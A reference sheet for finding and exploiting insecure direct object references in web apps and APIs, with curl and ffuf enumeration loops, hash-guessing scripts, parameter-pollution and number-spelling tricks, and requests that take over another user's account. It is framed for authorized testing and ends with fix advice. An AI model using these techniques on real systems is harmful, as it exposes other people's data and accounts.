---
title: Insecure direct object references — Reference
brand: ID<span>OR</span>
tagline: IDOR reference · by what the reference looks like
sub: The application knows who you are. It forgets to ask whether the thing is yours
---
A practical reference for finding and exploiting **insecure direct object references** (IDOR, or
broken object level authorization in an API). It is organised by what you see: a number, a name,
a hash, a refusal. Use only on systems you are authorized to test, and with two accounts of your
own whenever you can: `A` is yours, `B` is the account whose data you ask for.

# Workflow

```
1. Use every feature once as A, with a proxy open. Write down every value that names a record:
   in the path, the query string, the body, a hidden field, a cookie, a header, a JSON key.
2. For each one, ask for B's value with A's session. Compare with A's own answer.
3. Repeat for every action on the same record: view, print, export, edit, delete, share.
4. Refused? Ask in another way before giving up: twice, written differently, by another route.
5. Nothing visible changed? Look from B's side, or on the other pages that show that record.
```

```
B='http://TARGET'; X=(-b 'session=COOKIE_OF_A')
curl -s "${X[@]}" "$B/invoices/1043" -o mine.html -w '%{http_code} %{size_download}\n'
curl -s "${X[@]}" "$B/invoices/1042" -o theirs.html -w '%{http_code} %{size_download}\n'
```

# What the answer means

| With B's reference you get | It means | Next |
|---|---|---|
| **200** and B's data | IDOR | Sweep the whole range |
| **200** and your own data | That parameter is ignored: the session decides | Find where else the reference travels |
| **200** and the same "Saved" as always | You cannot tell from here | Check from B's side, or on another page |
| **200** and an empty list | Filtered by owner, or it does not exist | Compare with an impossible value |
| **403** for B's, **404** for an impossible one | The owner is checked, and you now know which records exist | Another action, another spelling, another route |
| **404** for both | Checked, and hidden as well | The same, with less hope |
| **302** to the login page | Your session is gone | Sign in again |
| **500** | Your value reached a query or a parser | Look for an injection in that same parameter |

# Finding the reference

## A number {#a-number}

The classic. Numbers that go up by one belong to everybody who came before you.

```
/invoices/1043          /order?id=1043          /api/users/27/orders
```

```
for n in $(seq 1001 1043); do
  curl -s "${X[@]}" "$B/invoices/$n" | grep -o 'FLAG{[^}]*}\|Client</dt><dd>[^<]*'
done
```

```
ffuf -u "$B/invoices/FUZZ" -b 'session=COOKIE' -w <(seq 1001 1043) -mc 200 -fs SIZE_OF_A_REFUSAL
```

Your own number tells you how many there are. Register twice and compare: two accounts created
one after the other get neighbouring numbers.

## A name or a file {#a-name-or-a-file}

```
/files/PP-2026-0164.txt        /download?file=invoice_27_2026-03.pdf        /profile?user=marta
```

Take the name apart: a prefix, a year, a counter, a client number, a date. Change one part at a
time. Zero padding matters: `seq -w 1 164` prints `001` to `164`, `printf '%04d' 93` prints `0093`.

```
for n in $(seq -w 1 164); do curl -s "${X[@]}" "$B/certificates/PP-2026-0$n.txt" | grep -l . ; done
```

## Encoded or hashed {#encoded-or-hashed}

| Looks like | Probably | Check |
|---|---|---|
| `MTA0Mw==`, `eyJwZXQiOjMxfQ==` | base64 | `printf %s 'eyJwZXQiOjMxfQ==' \| base64 -d` |
| `31303433` | hexadecimal | `printf %s 31303433 \| xxd -r -p` |
| 32 hex characters | MD5 | `printf %s 1043 \| md5sum` |
| 40 hex characters | SHA-1 | `printf %s 1043 \| sha1sum` |
| 64 hex characters | SHA-256 | `printf %s 1043 \| sha256sum` |

A hash is not a secret when what goes in is a small number. If the page shows the record's number
anywhere, hash that number and compare. Also try the number followed by a newline (`echo 1043`),
the base64 of the number, and your username or email.

```
ref() { printf %s "$1" | md5sum | cut -d' ' -f1; }
for n in $(seq 1 58); do curl -s "${X[@]}" "$B/results/view?ref=$(ref $n)" | grep -o 'FLAG{[^}]*}'; done
```

## Not in the URL {#not-in-the-url}

When changing the number in the address gives you your own data back, the application reads the
reference somewhere else. Look in:

```
cookies        Cookie: pp_pet=eyJwZXQiOjMxfQ%3D%3D          (%3D is =)
hidden fields  <input type="hidden" name="client_id" value="27">
the body       {"owner": 27, "text": "..."}
headers        X-User-Id: 27        X-Tenant: 3
```

```
curl -s -b "session=COOKIE; pp_pet=$(printf '{"pet":7}' | base64)" "$B/home"
```

A value that was checked when it was written (when you picked from a list of your own things) is
often trusted when it is read back.

## An identifier nobody could guess {#unguessable}

| Looks like | Is | Can it be guessed? |
|---|---|---|
| `xxxxxxxx-xxxx-1xxx-…` | UUID version 1: time and machine | Yes, with one of yours made just before and one just after |
| `xxxxxxxx-xxxx-4xxx-…` | UUID version 4: random | No. Find where it leaks |
| `xxxxxxxx-xxxx-7xxx-…`, a ULID | time, then random | No, but it tells you when it was made |
| `507f1f77bcf86cd799439011` | MongoDB ObjectId: time, process, counter | Nearly: the counter goes up by one |
| `6b2c74343a1f3` | PHP `uniqid()`: the time | Yes |

Random identifiers are not access control. They get printed: in the page of a comment or a
review, in an avatar address, in a search or autocomplete answer, in public JSON that carries
more fields than the page shows, in emails, in the answer to "create".

```
curl -s "$B/api/v2/spotlight"                      # public, and it names the winner's card
curl -s "${X[@]}" "$B/api/v2/cards/UUID_FROM_ABOVE"
```

# When it says no

## The same object, another action {#another-action}

Every action is its own piece of code with its own check, or without one.

```
/prescriptions/5023            403
/prescriptions/5023/print      ?        /prescriptions/5023.json    /prescriptions/5023/export
/prescriptions/5023/pdf        ?        /api/v1/prescriptions/5023  POST /prescriptions/5023/email
```

Use the 403 and 404 answers of the page that does check to list the records that exist, then try
the other actions only on those.

## Two identifiers at once {#two-identifiers}

If the program that checks and the program that fetches are not the same, give each its own value.

```
/api/statement?client=MINE&client=THEIRS         first for one, last for the other
/api/statement?client=MINE   with body client=THEIRS
/api/users/MINE/orders/THEIRS                    only the first number is checked
/api/orders?ids=MINE,THEIRS                      only the first, or "any of them is mine"
{"client": MINE, "client": THEIRS}               duplicate JSON keys
```

| Reads a repeated parameter as | Who |
|---|---|
| the last one | PHP, Ruby on Rails, Django |
| the first one | Java servlets, Flask, Go, most hand-written parsers |
| all of them | ASP.NET (joined with commas), Express (as a list) |

## The same number, written another way {#written-another-way}

Works when the check compares text, or when it looks the record up, finds nothing and lets you
through, while the code that fetches converts what you sent to a number.

```
233x   233abc   233-x   0233   +233 (%2b233)   233.0   2.33e2   0xe9   " 233" (%20233)   233%00
```

| Spelling | Read as 233 by |
|---|---|
| `233abc`, `233x` | PHP `(int)`, JavaScript `parseInt`, MySQL and MariaDB |
| `0233`, `+233` | almost everything |
| `233.0`, `2.33e2` | PHP, JavaScript `Number`, MySQL, SQLite |
| `0xe9` | JavaScript, Spring |

## Another route to the same object {#another-route}

```
/api/v1/…  instead of  /api/v2/…        the old version missed the fix
/visits/233.json   ?format=json          another renderer
/search?q=   /export   /feed   the PDF   another page prints the same record
/uploads/233.pdf                         the web server serves files and knows nothing of owners
```

# Writing and second order

## Changing what belongs to somebody else {#writing}

Reading is usually better guarded than writing. Look at every form that saves, shares or
deletes, and at the number it carries.

```
curl -s "${X[@]}" "$B/pets/12/sitters" -d 'username=A'        # add yourself to B's record
curl -s "${X[@]}" "$B/profile/edit" -d 'id=B&email=a@lab.test' # then "forgot my password" for B
```

| Change | Gives you |
|---|---|
| `email` | B's new password, through "forgot my password" |
| `password` (drop `old_password` if it is asked for) | The account |
| membership: sitters, collaborators, sharing | Legitimate access to the record from then on |
| `role`, `is_admin` | A role |
| `owner_id` of a record of yours | The reverse: you hand B something of yours |

Writes change real data. Test them against your own second account first.

## Second order {#second-order}

Sometimes nothing shows you B's record directly, but you can make one of **your** records point
at it, and another page follows the pointer.

```
1. POST /billing/use   profile_id=B's      -> "Saved". Your account now references B's profile.
2. GET  /invoices/MINE/print               -> the invoice is made out to that profile. All of it.
```

Where to look for the second page: the invoice or the PDF, the confirmation email, the export,
the summary shown to somebody else. The write is the bug, the read is where it shows.

# Reporting it

- State both accounts, the request, and what came back. One record proves it: do not download a
  whole table to make the point.
- Say what the reference was and where it travelled, and which action lacked the check.
- The fix is always the same: on the server, on every action, compare the owner of the record
  with the session, and scope the query (`WHERE id = ? AND client_id = ?`). Random identifiers,
  hashes and hidden fields are not a fix.
